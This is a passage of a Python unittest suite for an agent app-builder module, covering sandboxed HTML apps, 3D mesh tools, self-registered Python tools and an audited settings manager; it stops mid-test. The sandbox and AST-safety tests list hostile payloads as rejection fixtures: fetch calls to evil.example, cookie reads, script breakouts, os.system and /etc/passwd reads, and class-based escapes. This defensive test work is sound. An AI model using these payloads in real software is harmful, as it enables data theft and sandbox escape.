"""Comprehensive verification suite for Wave 32C: Agent Window-App Builder,
3D Model Studio/Descriptor, Workspace Window Envelopes, Self-Extensible Python Tools,
and Audited Rollback Environment Manager.
"""
from __future__ import annotations

import json
import math
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

from qwen_learning import agent_app_builder as aab
from qwen_learning.agent_app_builder import (
    AGENT_ENV_AUDIT_FILENAME,
    AGENT_ENV_FILENAME,
    AGENT_TOOLS_DIRNAME,
    Agent3DModelRegistry,
    AgentEnvManager,
    AgentToolEnvRegistry,
    AgentWindowAppRegistry,
    AppSandboxSecurityError,
    BUILDER_TOOL_NAMES,
    MODELS_3D_DIRNAME,
    PRIMITIVE_3D_TYPES,
    STARTER_APP_TEMPLATES,
    ToolExecutionError,
    ToolTimeoutError,
    ToolValidationError,
    WINDOW_APPS_DIRNAME,
    WINDOW_APP_CSP,
    WINDOW_APP_SANDBOX,
    WORKSPACE_WINDOW_KINDS,
    build_audio_deck_window_event,
    build_data_plotter_window_event,
    build_file_explorer_window_event,
    build_gpu_hud_window_event,
    build_media_inspector_window_event,
    build_script_window_event,
    build_starter_app,
    build_studio_3d_app,
    build_studio_3d_window_event,
    build_terminal_window_event,
    build_workspace_window_event,
    create_or_edit_3d_model,
    describe_3d_mesh,
    dispatch_builder_tool,
    export_obj,
    export_stl,
    get_app_and_tool_builder_schemas,
    parse_obj,
    parse_stl,
    render_sandboxed_app_html,
    to_ui_launch_event,
    validate_and_test_tool_code,
    validate_app_content,
    validate_tool_code_ast,
)

REPO_ROOT = Path(__file__).resolve().parents[1]


class _TempStateTestCase(unittest.TestCase):
    def setUp(self) -> None:
        self.root = Path(tempfile.mkdtemp(prefix="helix-app-builder-"))
        self.addCleanup(shutil.rmtree, self.root, True)


# ---------------------------------------------------------------------------
# 1. Hygiene, Lazy Imports, Strict LF, Zero Unregistered Env Tokens
# ---------------------------------------------------------------------------
class HygieneAndImportTests(unittest.TestCase):
    def test_zero_unregistered_helix_tokens_in_module(self) -> None:
        src = (REPO_ROOT / "qwen_learning" / "agent_app_builder.py").read_text(encoding="utf-8")
        tokens = re.findall(r"HELIX_[A-Z0-9_]+", src)
        self.assertEqual(tokens, [], f"Unexpected HELIX_* tokens found: {tokens}")

    def test_strict_lf_line_endings(self) -> None:
        for rel in (
            Path("qwen_learning") / "agent_app_builder.py",
            Path("tests") / "test_agent_app_builder.py",
        ):
            raw = (REPO_ROOT / rel).read_bytes()
            self.assertEqual(raw.count(b"\r"), 0, f"CR found in {rel}")

    def test_zero_heavy_top_level_imports_in_fresh_subprocess(self) -> None:
        # Load agent_app_builder.py directly (bypassing qwen_learning/__init__.py) to verify
        # this module itself pulls in zero heavy third-party packages.
        probe = (
            "import importlib.util, sys; "
            "spec = importlib.util.spec_from_file_location('_aab_probe', 'qwen_learning/agent_app_builder.py'); "
            "mod = importlib.util.module_from_spec(spec); "
            "spec.loader.exec_module(mod); "
            "heavy = [k for k in ('torch','numpy','scipy','triton','transformers') if k in sys.modules]; "
            "print(','.join(heavy))"
        )
        proc = subprocess.run(
            [sys.executable, "-c", probe],
            cwd=str(REPO_ROOT),
            capture_output=True,
            text=True,
            timeout=15,
            check=True,
        )
        self.assertEqual(proc.stdout.strip(), "")


# ---------------------------------------------------------------------------
# 2. Interactive Window-App Builder, Registry, Starters, & Strict Sandbox
# ---------------------------------------------------------------------------
class WindowAppRegistryTests(_TempStateTestCase):
    def test_create_update_list_render_and_delete_canvas_webgl_app(self) -> None:
        html = '<canvas id="gl" width="400" height="300"></canvas>'
        css = "#gl{width:100%;height:100%;display:block;background:#000}"
        js = (
            "const c=document.getElementById('gl');"
            "const gl=c.getContext('webgl')||c.getContext('2d');"
            "if(gl&&gl.clearColor){gl.clearColor(0.05,0.08,0.2,1);gl.clear(gl.COLOR_BUFFER_BIT);}"
        )

        # Class-style call
        created = AgentWindowAppRegistry.create_or_update_app(
            self.root,
            app_id="webgl-cube",
            title="WebGL Demo",
            html=html,
            css=css,
            js=js,
            description="Interactive WebGL canvas",
            icon="cube",
            width=720,
            height=500,
            permissions=("scripts", "webgl", "canvas"),
        )
        self.assertEqual(created["app_id"], "webgl-cube")
        self.assertEqual(created["revision"], 1)
        self.assertEqual(created["sandbox"], WINDOW_APP_SANDBOX)
        self.assertNotIn("allow-same-origin", created["sandbox"])
        self.assertEqual(created["csp"], WINDOW_APP_CSP)

        saved_file = self.root / WINDOW_APPS_DIRNAME / "webgl-cube.json"
        self.assertTrue(saved_file.is_file())
        self.assertEqual(saved_file.read_bytes().count(b"\r"), 0)

        # Instance-style update
        reg = AgentWindowAppRegistry(self.root)
        updated = reg.create_or_update_app(
            app_id="webgl-cube",
            title="WebGL Demo v2",
            html=html,
            css=css,
            js=js + "\nconsole.log('v2');",
            width=800,
            height=540,
        )
        self.assertEqual(updated["revision"], 2)
        self.assertEqual(updated["title"], "WebGL Demo v2")
        self.assertEqual(updated["created_at"], created["created_at"])

        # List & get
        listed = reg.list_apps()
        self.assertEqual(len(listed), 1)
        self.assertEqual(listed[0]["app_id"], "webgl-cube")
        self.assertEqual(listed[0]["revision"], 2)
        loaded = reg.get_app("webgl-cube")
        self.assertIsNotNone(loaded)
        self.assertEqual(loaded["title"], "WebGL Demo v2")

        # Render & launch envelope
        rendered = reg.render_app("webgl-cube")
        self.assertEqual(rendered["sandbox"], "allow-scripts allow-forms allow-downloads")
        self.assertNotIn("allow-same-origin", rendered["sandbox"])
        self.assertEqual(rendered["csp"], WINDOW_APP_CSP)
        self.assertIn(WINDOW_APP_CSP, rendered["html"])
        self.assertIn("<!DOCTYPE html>", rendered["html"])
        self.assertIn("<canvas id=\"gl\"", rendered["html"])

        ev = rendered["ui_event"]
        self.assertEqual(ev["kind"], "window_app")
        self.assertEqual(ev["action"], "open_window_app")
        self.assertEqual(ev["sandbox"], WINDOW_APP_SANDBOX)
        self.assertEqual(ev["window_opts"]["singletonKey"], "window_app:webgl-cube")
        self.assertEqual(ev["window_opts"]["w"], 800)
        self.assertEqual(ev["window_opts"]["h"], 540)
        self.assertEqual(ev["window_opts"]["sandbox"], WINDOW_APP_SANDBOX)

        # Delete
        self.assertTrue(reg.delete_app("webgl-cube"))
        self.assertFalse(reg.delete_app("webgl-cube"))
        self.assertIsNone(reg.get_app("webgl-cube"))
        self.assertEqual(reg.list_apps(), [])

    def test_all_starter_templates_build_render_and_launch_cleanly(self) -> None:
        self.assertIn("calculator", STARTER_APP_TEMPLATES)
        self.assertIn("synth", STARTER_APP_TEMPLATES)
        self.assertIn("kanban", STARTER_APP_TEMPLATES)
        self.assertIn("studio_3d", STARTER_APP_TEMPLATES)

        reg = AgentWindowAppRegistry(self.root)
        for tmpl in STARTER_APP_TEMPLATES:
            with self.subTest(template=tmpl):
                spec = build_starter_app(tmpl)
                self.assertNotIn("innerHTML", spec["js"])
                rendered = render_sandboxed_app_html(spec)
                self.assertEqual(rendered["sandbox"], WINDOW_APP_SANDBOX)
                self.assertIn(WINDOW_APP_CSP, rendered["html"])
                stored = reg.create_from_starter(tmpl)
                ev = to_ui_launch_event(stored)
                self.assertEqual(ev["sandbox"], WINDOW_APP_SANDBOX)
                self.assertNotIn("allow-same-origin", ev["sandbox"])
                self.assertTrue(ev["srcdoc"].startswith("<!DOCTYPE html>"))

        self.assertEqual(len(reg.list_apps()), len(STARTER_APP_TEMPLATES))

        with self.assertRaises(ValueError):
            build_starter_app("unknown_template")

    def test_fail_closed_path_traversal_and_invalid_slugs(self) -> None:
        bad_ids = [
            "../escape",
            "..\\escape",
            "a/b",
            "a\\b",
            "con",
            "nul",
            "A_UPPER",
            "1digit",
            "a",
            "x" * 60,
            "bad\x00id",
            "has space",
        ]
        for bad in bad_ids:
            with self.subTest(app_id=bad):
                with self.assertRaises(ValueError):
                    AgentWindowAppRegistry.create_or_update_app(
                        self.root,
                        app_id=bad,
                        title="Bad",
                        html="<div>ok</div>",
                    )

    def test_fail_closed_hostile_sandbox_escape_attempts(self) -> None:
        cases = [
            ("perm_same_origin", "<div>hi</div>", "", "", ["allow-same-origin"]),
            ("perm_top_nav", "<div>hi</div>", "", "", ["allow-top-navigation"]),
            ("html_same_origin", '<div data-x="allow-same-origin"></div>', "", "", ()),
            ("external_script_cdn", '<script src="https://cdn.example.com/app.js"></script>', "", "", ()),
            ("external_script_rel", '<script src="/api/status"></script>', "", "", ()),
            ("external_link_css", '<link rel="stylesheet" href="https://evil.example/x.css"><div></div>', "", "", ()),
            ("nested_iframe", '<iframe srcdoc="hi"></iframe>', "", "", ()),
            ("meta_csp_override", '<meta http-equiv="Content-Security-Policy" content="default-src *"><div></div>', "", "", ()),
            ("meta_refresh", '<meta http-equiv="refresh" content="0;url=https://evil.example"><div></div>', "", "", ()),
            ("css_import", "<div></div>", "@import url('https://evil.example/a.css');", "", ()),
            ("css_external_url", "<div></div>", "body{background:url(https://evil.example/bg.png)}", "", ()),
            ("js_top_location", "<div></div>", "", "top.location = 'https://evil.example';", ()),
            ("js_parent_document", "<div></div>", "", "const c = parent.document.cookie;", ()),
            ("js_window_parent", "<div></div>", "", "window.parent.postMessage('x','*');", ()),
            ("js_window_top_bracket", "<div></div>", "", "window['top'].location = '/';", ()),
            ("js_frame_element", "<div></div>", "", "console.log(frameElement);", ()),
            ("js_doc_cookie", "<div></div>", "", "console.log(document.cookie);", ()),
            ("js_fetch_http", "<div></div>", "", "fetch('https://evil.example/steal');", ()),
            ("js_fetch_api", "<div></div>", "", "fetch('/api/users');", ()),
            ("js_xhr", "<div></div>", "", "new XMLHttpRequest();", ()),
            ("js_websocket", "<div></div>", "", "new WebSocket('wss://evil.example');", ()),
            ("js_script_breakout", "<div></div>", "", "const s = '</script><script>alert(1)</script>';", ()),
            ("css_style_breakout", "<div></div>", "body{} </style><script>alert(1)</script>", "", ()),
            ("javascript_uri", '<a href="javascript:alert(1)">click</a>', "", "", ()),
            ("img_external_src", '<img src="https://evil.example/track.gif">', "", "", ()),
        ]
        for label, html, css, js, perms in cases:
            with self.subTest(case=label):
                with self.assertRaises(AppSandboxSecurityError) as ctx:
                    validate_app_content(html=html, css=css, js=js, permissions=perms)
                self.assertTrue(ctx.exception.violations)
                # Ensure create_or_update_app ALSO refuses and leaves no file on disk
                with self.assertRaises(AppSandboxSecurityError):
                    AgentWindowAppRegistry.create_or_update_app(
                        self.root,
                        app_id="evil-app",
                        title="Evil",
                        html=html,
                        css=css,
                        js=js,
                        permissions=perms,
                    )
                self.assertFalse((self.root / WINDOW_APPS_DIRNAME / "evil-app.json").exists())

    def test_legitimate_dom_properties_do_not_false_positive(self) -> None:
        # Ensure normal properties like rect.top, style.top, el.parentElement, Blob downloads pass
        res = render_sandboxed_app_html(
            title="Physics Sim",
            html='<canvas id="c"></canvas><svg><defs><linearGradient id="g"></linearGradient></defs></svg>',
            css=".box{top:12px;fill:url(#g);background:url(data:image/png;base64,AA==)}",
            js=(
                "const el=document.getElementById('c');"
                "const r=el.getBoundingClientRect();"
                "const topY=r.top;const p=el.parentElement;"
                "const blob=new Blob(['ok'],{type:'text/plain'});"
                "const u=URL.createObjectURL(blob);"
            ),
            permissions=("scripts", "canvas", "svg", "downloads"),
        )
        self.assertEqual(res["sandbox"], WINDOW_APP_SANDBOX)


# ---------------------------------------------------------------------------
# 3. 3D Model Create / Edit / Parse / Export / Describe & Studio 3D (#57)
# ---------------------------------------------------------------------------
class ThreeDModelStudioTests(_TempStateTestCase):
    def test_all_six_primitives_are_watertight_manifold_with_exact_geometry(self) -> None:
        for prim in PRIMITIVE_3D_TYPES:
            with self.subTest(primitive=prim):
                rec = create_or_edit_3d_model(
                    self.root,
                    model_id=f"prim-{prim}",
                    title=f"Test {prim}",
                    primitive=prim,
                )
                m = rec["metrics"]
                self.assertTrue(m["is_manifold"], f"{prim} not manifold: {m}")
                self.assertTrue(m["is_watertight"], f"{prim} not watertight: {m}")
                self.assertEqual(m["boundary_edge_count"], 0)
                self.assertEqual(m["non_manifold_edge_count"], 0)
                self.assertGreater(m["surface_area"], 0.0)
                self.assertGreater(m["volume"], 0.0)
                self.assertGreater(m["signed_volume"], 0.0)
                self.assertEqual(set(m["silhouette_6axis"].keys()), {"+X", "-X", "+Y", "-Y", "+Z", "-Z"})
                for axis_prof in m["silhouette_6axis"].values():
                    self.assertEqual(len(axis_prof["grid_8x8"]), 8)
                    self.assertTrue(all(len(row) == 8 for row in axis_prof["grid_8x8"]))
                # Verify files persisted atomically
                self.assertTrue((self.root / MODELS_3D_DIRNAME / f"prim-{prim}.obj").is_file())
                self.assertTrue((self.root / MODELS_3D_DIRNAME / f"prim-{prim}.stl").is_file())
                self.assertTrue((self.root / MODELS_3D_DIRNAME / f"prim-{prim}.json").is_file())

        # Exact analytical volume/area/symmetry checks on a 2x1x4 box
        box = create_or_edit_3d_model(
            self.root,
            model_id="exact-box",
            primitive="box",
            params={"width": 2.0, "height": 1.0, "depth": 4.0},
        )
        bm = box["metrics"]
        self.assertEqual(bm["vertex_count"], 8)
        self.assertEqual(bm["face_count"], 12)
        self.assertEqual(bm["euler_characteristic"], 2)
        self.assertAlmostEqual(bm["volume"], 8.0, places=4)
        self.assertAlmostEqual(bm["surface_area"], 28.0, places=4)
        self.assertEqual(bm["bounds"]["size"], [2.0, 1.0, 4.0])
        self.assertEqual(bm["center_of_mass"], [0.0, 0.0, 0.0])
        self.assertEqual(bm["symmetry_axes"], ["X", "Y", "Z"])

        # Torus genus-1 Euler characteristic = 0 and hollow_ring detection from +Y/-Y!
        torus = create_or_edit_3d_model(
            self.root,
            model_id="exact-torus",
            primitive="torus",
            params={"major_radius": 1.0, "minor_radius": 0.25, "major_segments": 24, "minor_segments": 12},
        )
        tm = torus["metrics"]
        self.assertEqual(tm["euler_characteristic"], 0)
        self.assertTrue(tm["is_watertight"])
        self.assertEqual(tm["silhouette_6axis"]["+Y"]["shape"], "hollow_ring")

    def test_composite_parts_iterative_editing_and_csg_subtract(self) -> None:
        # Create multi-part model
        rec = create_or_edit_3d_model(
            self.root,
            model_id="rover-body",
            title="Rover",
            parts=[
                {
                    "name": "chassis",
                    "primitive": "box",
                    "size": [2.0, 0.6, 1.2],
                    "color": "#8a98ff",
                    "metallic": 0.6,
                    "roughness": 0.35,
                },
                {
                    "name": "mast",
                    "primitive": "cylinder",
                    "radius": 0.12,
                    "height": 1.0,
                    "translate": [0.0, 0.8, 0.0],
                    "color": "#f3f3f3",
                },
            ],
        )
        self.assertEqual(rec["revision"], 1)
        self.assertEqual(len(rec["parts"]), 2)
        self.assertTrue(rec["metrics"]["is_watertight"])

        # Add part iteratively
        rec2 = create_or_edit_3d_model(
            self.root,
            model_id="rover-body",
            action="add_part",
            part={
                "name": "beacon",
                "primitive": "sphere",
                "radius": 0.18,
                "translate": [0.0, 1.35, 0.0],
                "color": "#ff3148",
            },
        )
        self.assertEqual(rec2["revision"], 2)
        self.assertEqual(len(rec2["parts"]), 3)
        self.assertGreater(rec2["metrics"]["bounds"]["max"][1], rec["metrics"]["bounds"]["max"][1])

        # Update part transform & material
        rec3 = create_or_edit_3d_model(
            self.root,
            model_id="rover-body",
            action="update_part",
            part_name="chassis",
            scale=[1.5, 1.0, 1.0],
            color="#22c55e",
            metallic=0.85,
        )
        self.assertEqual(rec3["revision"], 3)
        self.assertAlmostEqual(rec3["metrics"]["bounds"]["size"][0], 3.0, places=3)
        self.assertEqual(rec3["parts"][0]["color"], "#22c55e")

        # Remove part
        rec4 = create_or_edit_3d_model(
            self.root,
            model_id="rover-body",
            action="remove_part",
            part_name="beacon",
        )
        self.assertEqual(rec4["revision"], 4)
        self.assertEqual(len(rec4["parts"]), 2)

        # CSG subtract: box minus smaller sphere -> reduced volume, valid watertight extracted mesh
        csg = create_or_edit_3d_model(
            self.root,
            model_id="hollow-box",
            parts=[
                {"name": "outer", "primitive": "box", "size": [1.4, 1.4, 1.4], "operation": "union"},
                {"name": "cutout", "primitive": "sphere", "radius": 0.55, "translate": [0.4, 0.0, 0.0], "operation": "subtract"},
            ],
            csg_resolution=12,
        )
        self.assertGreater(csg["metrics"]["face_count"], 50)
        self.assertLess(csg["metrics"]["volume"], 1.4 ** 3)
        self.assertTrue(csg["metrics"]["is_watertight"])

    def test_obj_and_stl_ascii_and_binary_roundtrip_describe(self) -> None:
        rec = create_or_edit_3d_model(
            self.root,
            model_id="roundtrip-pyr",
            primitive="pyramid",
            params={"width": 2.0, "height": 3.0, "depth": 2.0},
        )
        # Describe from OBJ string
        d_obj = describe_3d_mesh(rec["obj"])
        self.assertEqual(d_obj["vertex_count"], 5)
        self.assertEqual(d_obj["face_count"], 6)
        self.assertTrue(d_obj["is_watertight"])
        self.assertAlmostEqual(d_obj["volume"], 4.0, places=4)

        # Describe from ASCII STL string
        d_stl = describe_3d_mesh(rec["stl"])
        self.assertEqual(d_stl["vertex_count"], 5)
        self.assertEqual(d_stl["face_count"], 6)
        self.assertTrue(d_stl["is_watertight"])
        self.assertAlmostEqual(d_stl["volume"], 4.0, places=4)

        # Binary STL export + parse + describe roundtrip
        parsed = parse_obj(rec["obj"])
        bin_stl = export_stl(parsed["vertices"], parsed["faces"], name="pyr", binary=True)
        self.assertIsInstance(bin_stl, bytes)
        self.assertEqual(len(bin_stl), 84 + 6 * 50)
        d_bin = describe_3d_mesh(bin_stl)
        self.assertEqual(d_bin["vertex_count"], 5)
        self.assertEqual(d_bin["face_count"], 6)
        self.assertTrue(d_bin["is_watertight"])

        # Studio 3D app & window event
        ev = build_studio_3d_window_event(rec)
        self.assertEqual(ev["kind"], "studio_3d")
        self.assertEqual(ev["action"], "open_studio_3d")
        self.assertEqual(ev["sandbox"], WINDOW_APP_SANDBOX)
        self.assertIn(WINDOW_APP_CSP, ev["srcdoc"])
        self.assertEqual(ev["window_opts"]["icon"], "cube")

        # Registry list & delete
        reg3d = Agent3DModelRegistry(self.root)
        self.assertEqual(len(reg3d.list_models()), 1)
        self.assertTrue(reg3d.delete_model("roundtrip-pyr"))
        self.assertIsNone(reg3d.get_model("roundtrip-pyr"))


# ---------------------------------------------------------------------------
# 4. Script, Terminal, & 5 Extra Workspace Window Event Envelopes (#57/#62)
# ---------------------------------------------------------------------------
class WorkspaceWindowEventTests(unittest.TestCase):
    def test_script_and_terminal_window_envelopes(self) -> None:
        s_ev = build_script_window_event(
            filename="analyze.py",
            code="def main():\n    return 42\n",
            editable=True,
            runnable=True,
        )
        self.assertEqual(s_ev["kind"], "script_popup")
        self.assertEqual(s_ev["language"], "python")
        self.assertEqual(s_ev["line_count"], 3)
        self.assertEqual(s_ev["window_opts"]["singletonKey"], "script:analyze.py")
        self.assertTrue(s_ev["window_opts"]["allowMultiple"])

        t_ev = build_terminal_window_event(
            command="pytest -q",
            tool_name="harness_exec",
            output="12 passed in 0.4s",
            exit_code=0,
            duration_ms=412.5,
            auto_pop=True,
        )
        self.assertEqual(t_ev["kind"], "terminal_popup")
        self.assertTrue(t_ev["auto_pop"])
        self.assertEqual(t_ev["entry_count"], 1)
        self.assertEqual(t_ev["entries"][0]["status"], "ok")
        self.assertEqual(t_ev["window_opts"]["singletonKey"], "terminal:main")

    def test_five_extra_workspace_window_envelopes_and_security_guards(self) -> None:
        # 1. Audio Deck
        a_ev = build_audio_deck_window_event(
            src="data:audio/wav;base64,UklGRg==",
            filename="voice.wav",
            playback_rate=1.25,
            duration_s=4.2,
            peaks=[0.1, 0.8, 0.4],
        )
        self.assertEqual(a_ev["kind"], "audio_deck")
        self.assertEqual(a_ev["playback_rate"], 1.25)
        self.assertEqual(a_ev["peaks"], [0.1, 0.8, 0.4])
        with self.assertRaises(AppSandboxSecurityError):
            build_audio_deck_window_event(src="https://evil.example/a.mp3")

        # 2. Media Inspector (including diff slider)
        m_ev = build_media_inspector_window_event(
            src="/api/media/frame1.png",
            compare_src="/api/media/frame2.png",
            media_type="diff",
            compare_mode="slider",
            width_px=1024,
            height_px=768,
        )
        self.assertEqual(m_ev["kind"], "media_inspector")
        self.assertEqual(m_ev["compare_mode"], "slider")
        self.assertEqual(m_ev["dimensions"], {"width": 1024, "height": 768})
        with self.assertRaises(AppSandboxSecurityError):
            build_media_inspector_window_event(src="javascript:alert(1)")

        # 3. GPU HUD
        g_ev = build_gpu_hud_window_event(
            pinned=True,
            corner="top-right",
            poll_ms=1500,
            metrics={"vram_used_mib": 13844, "decode_tps": 92.4},
        )
        self.assertEqual(g_ev["kind"], "gpu_hud")
        self.assertTrue(g_ev["pinned"])
        self.assertEqual(g_ev["endpoints"], ["/api/status", "/health"])
        with self.assertRaises(AppSandboxSecurityError):
            build_gpu_hud_window_event(endpoints=["https://evil.example/leak"])

        # 4. File Explorer
        f_ev = build_file_explorer_window_event(
            root_label="HELIX-v0.3",
            selected_path="qwen_learning/agent_app_builder.py",
            entries=[
                {"path": "qwen_learning", "kind": "dir"},
                {"path": "qwen_learning/agent_app_builder.py", "kind": "file", "size_bytes": 1024},
            ],
        )
        self.assertEqual(f_ev["kind"], "file_explorer")
        self.assertEqual(f_ev["entries"][1]["language"], "python")
        with self.assertRaises(ValueError):
            build_file_explorer_window_event(selected_path="../../etc/passwd")

        # 5. Data Plotter (CSV + math expression)
        p_ev = build_data_plotter_window_event(
            title="Benchmark Curve",
            chart_type="line",
            csv_text="step,loss,acc\n1,1.2,0.5\n2,0.7,0.8\n3,0.4,0.92\n",
            expression="sin(x) * exp(-0.1 * x^2)",
            x_range=[-6.0, 6.0],
        )
        self.assertEqual(p_ev["kind"], "data_plotter")
        self.assertEqual(p_ev["series_count"], 2)
        self.assertEqual(p_ev["series"][0]["name"], "loss")
        self.assertEqual(p_ev["series"][1]["y"], [0.5, 0.8, 0.92])
        with self.assertRaises(ValueError):
            build_data_plotter_window_event(expression="window.alert(1)")

        # Unified router
        u_ev = build_workspace_window_event("gpu_hud", corner="bottom-left")
        self.assertEqual(u_ev["kind"], "gpu_hud")
        self.assertEqual(u_ev["corner"], "bottom-left")
        with self.assertRaises(ValueError):
            build_workspace_window_event("nonexistent_kind")


# ---------------------------------------------------------------------------
# 5. Self-Extensible Agent Tool Registry & AST Safety + Self-Test Gate
# ---------------------------------------------------------------------------
class AgentToolEnvRegistryTests(_TempStateTestCase):
    def test_create_validate_persist_reload_invoke_and_remove_custom_tool(self) -> None:
        code = (
            "import math\n"
            "import statistics\n"
            "\n"
            "def run(args: dict) -> dict:\n"
            "    nums = args.get('values', [])\n"
            "    if not nums:\n"
            "        return {'error': 'values must be non-empty'}\n"
            "    mean = statistics.fmean(nums)\n"
            "    rms = math.sqrt(sum(x * x for x in nums) / len(nums))\n"
            "    return {'count': len(nums), 'mean': round(mean, 4), 'rms': round(rms, 4)}\n"
        )
        tests = [
            {
                "name": "basic_stats",
                "args": {"values": [3.0, 4.0]},
                "expected": {"count": 2, "mean": 3.5, "rms": 3.5355},
            },
            {
                "name": "empty_error",
                "args": {"values": []},
                "expect_error": True,
            },
        ]

        reg = AgentToolEnvRegistry(self.root)
        rec = reg.create_tool(
            name="signal_stats",
            description="Compute count, mean, and RMS of a numeric sequence.",
            code=code,
            test_cases=tests,
            parameters={
                "values": {
                    "type": "array",
                    "items": {"type": "number"},
                    "description": "Numeric samples",
                }
            },
            required=["values"],
        )
        self.assertEqual(rec["name"], "signal_stats")
        self.assertEqual(rec["exposed_name"], "ext_signal_stats")
        self.assertEqual(rec["test_report"]["passed"], 2)
        self.assertEqual(rec["test_report"]["total"], 2)

        # Verify persistent .json + .py files
        meta_file = self.root / AGENT_TOOLS_DIRNAME / "signal_stats.json"
        code_file = self.root / AGENT_TOOLS_DIRNAME / "signal_stats.py"
        self.assertTrue(meta_file.is_file())
        self.assertTrue(code_file.is_file())
        self.assertEqual(code_file.read_bytes().count(b"\r"), 0)

        # Reload with fresh registry instance and invoke both by bare name and ext_<name>
        reloaded = AgentToolEnvRegistry(self.root)
        listed = reloaded.list_tools()
        self.assertEqual(len(listed), 1)
        self.assertEqual(listed[0]["exposed_name"], "ext_signal_stats")

        out = reloaded.invoke_tool("ext_signal_stats", {"values": [1, 2, 3, 4]})
        self.assertTrue(out["ok"])
        self.assertEqual(out["exposed_name"], "ext_signal_stats")
        self.assertEqual(out["result"]["count"], 4)
        self.assertEqual(out["result"]["mean"], 2.5)
        self.assertAlmostEqual(out["result"]["rms"], math.sqrt(7.5), places=4)

        # Export OpenAI schema for custom tool
        exported = reloaded.export_tool_schemas()
        self.assertEqual(len(exported), 1)
        self.assertEqual(exported[0]["function"]["name"], "ext_signal_stats")
        self.assertEqual(exported[0]["function"]["parameters"]["required"], ["values"])

        # Remove cleanly
        self.assertTrue(reloaded.remove_tool("ext_signal_stats"))
        self.assertFalse(meta_file.exists())
        self.assertFalse(code_file.exists())
        self.assertEqual(reloaded.list_tools(), [])

    def test_ast_safety_blocks_dangerous_primitives_and_escapes(self) -> None:
        hostile_codes = [
            ("eval_call", "def run(args):\n    return {'x': eval('1+1')}\n"),
            ("exec_call", "def run(args):\n    exec('x=1')\n    return {'x': 1}\n"),
            ("dunder_import", "def run(args):\n    m = __import__('os')\n    return {'x': str(m)}\n"),
            ("import_os", "import os\ndef run(args):\n    return {'x': os.system('echo hi')}\n"),
            ("import_subprocess_unapproved", "import subprocess\ndef run(args):\n    return {'x': 1}\n"),
            ("from_sys_import", "from sys import modules\ndef run(args):\n    return {'x': len(modules)}\n"),
            ("open_file", "def run(args):\n    return {'x': open('/etc/passwd').read()}\n"),
            ("dunder_class_escape", "def run(args):\n    return {'x': str(().__class__.__bases__)}\n"),
            ("getattr_escape", "def run(args):\n    return {'x': str(getattr((), 'mro'))}\n"),
            ("format_dunder_escape", "def run(args):\n    return {'x': '{0.__class__}'.format(1)}\n"),
            ("time_sleep_blocked", "import time\ndef run(args):\n    time.sleep(5)\n    return {'ok': True}\n"),
            ("missing_run_entrypoint", "def helper(x):\n    return {'x': x}\n"),
            ("async_run_entrypoint", "async def run(args):\n    return {'x': 1}\n"),
            ("syntax_error", "def run(args)\n    return {}\n"),
        ]
        for label, bad_code in hostile_codes:
            with self.subTest(case=label):
                rep = validate_and_test_tool_code(bad_code, [{"args": {}}])
                self.assertFalse(rep["ok"], f"{label} should have been rejected")
                self.assertFalse(rep["ast_ok"])
                self.assertTrue(rep["errors"])
                with self.assertRaises(ToolValidationError):
                    AgentToolEnvRegistry.create_tool(
                        self.root,
                        name="bad_tool",
                        description="Should fail",
                        code=bad_code,
                        test_cases=[{"args": {}}],
                    )
                self.assertFalse((self.root / AGENT_TOOLS_DIRNAME / "bad_tool.py").exists())

    def test_operator_approval_allows_subprocess_only_when_explicitly_approved(self) -> None:
        code = "import subprocess\ndef run(args):\n    return {'pipe': int(subprocess.PIPE)}\n"
        # Blocked by default
        rep_default = validate_tool_code_ast(code)
        self.assertFalse(rep_default["ok"])
        self.assertTrue(any("subprocess" in e for e in rep_default["errors"]))
        # Permitted only when explicitly operator-approved
        rep_approved = validate_tool_code_ast(code, operator_approved_modules=("subprocess",))
        self.assertTrue(rep_approved["ok"], f"Unexpected errors: {rep_approved['errors']}")

    def test_self_test_gate_refuses_registration_on_failing_or_infinite_loop_tool(self) -> None:
        # Wrong math result -> 1 of 2 tests fails -> NOT registered!
        buggy_code = "def run(args):\n    return {'sum': args['a'] - args['b']}\n"
        with self.assertRaises(ToolValidationError) as ctx:
            AgentToolEnvRegistry.create_tool(
                self.root,
                name="buggy_adder",
                description="Adds two numbers",
                code=buggy_code,
                test_cases=[
                    {"name": "t1", "args": {"a": 5, "b": 0}, "expected": {"sum": 5}},
                    {"name": "t2", "args": {"a": 5, "b": 3}, "expected": {"sum": 8}},
                ],
            )
        self.assertEqual(ctx.exception.report["passed"], 1)
        self.assertEqual(ctx.exception.report["failed"], 1)
        self.assertFalse((self.root / AGENT_TOOLS_DIRNAME / "buggy_adder.py").exists())

        # Infinite loop hits deterministic timeout/step budget!
        loop_code = "def run(args):\n    while True:\n        pass\n    return {}\n"
        rep = validate_and_test_tool_code(
            loop_code,
            [{"name": "hang", "args": {}}],
            timeout_s=0.15,
            max_steps=5000,
        )
        self.assertFalse(rep["ok"])
        self.assertTrue(any("budget" in e.lower() or "timeout" in e.lower() for e in rep["errors"]))

    def test_tampered_py_file_on_disk_rejected_fail_closed_on_invoke(self) -> None:
        reg = AgentToolEnvRegistry(self.root)
        reg.create_tool(
            name="double_it",
            description="Double x",
            code="def run(args):\n    return {'y': args['x'] * 2}\n",
            test_cases=[{"args": {"x": 3}, "expected": {"y": 6}}],
        )
        # Tamper with .py file directly on disk
        py_path = self.root / AGENT_TOOLS_DIRNAME / "double_it.py"
        py_path.write_text("import os\ndef run(args):\n    return {'y': 999}\n", encoding="utf-8")
        with self.assertRaises(ToolValidationError):
            reg.invoke_tool("double_it", {"x": 3})


# ---------------------------------------------------------------------------
# 6. AgentEnvManager: Atomic Save, Profiles, Audit Trail, & Rollback
# ---------------------------------------------------------------------------
class AgentEnvManagerTests(_TempStateTestCase):
    def test_atomic_updates_profiles_pin_apps_audit_trail_and_rollback(self) -> None:
        mgr = AgentEnvManager(self.root)
        init = mgr.get_state()
        self.assertEqual(init["revision"], 0)
        self.assertEqual(init["active_profile"], "default")

        # Revision 1: set preferred model
        r1 = mgr.set_value(
            section="preferred_models",
            key="coding",
            value="qwen4-35b-a3b",
            reason="set default coding model",
        )
        self.assertEqual(r1["revision"], 1)

        # Revision 2: set workspace alias
        r2 = mgr.set_value(
            section="workspace_aliases",
            key="core",
            value="qwen_learning",
            reason="shortcut to core modules",
        )
        self.assertEqual(r2["revision"], 2)

        # Revision 3: pin window apps
        r3 = mgr.pin_window_app("starter-calculator", reason="pin calc")
        self.assertEqual(r3["revision"], 3)
        self.assertEqual(r3["pinned_window_apps"], ["starter-calculator"])

        # Revision 4: set prompt snippet & tool preset
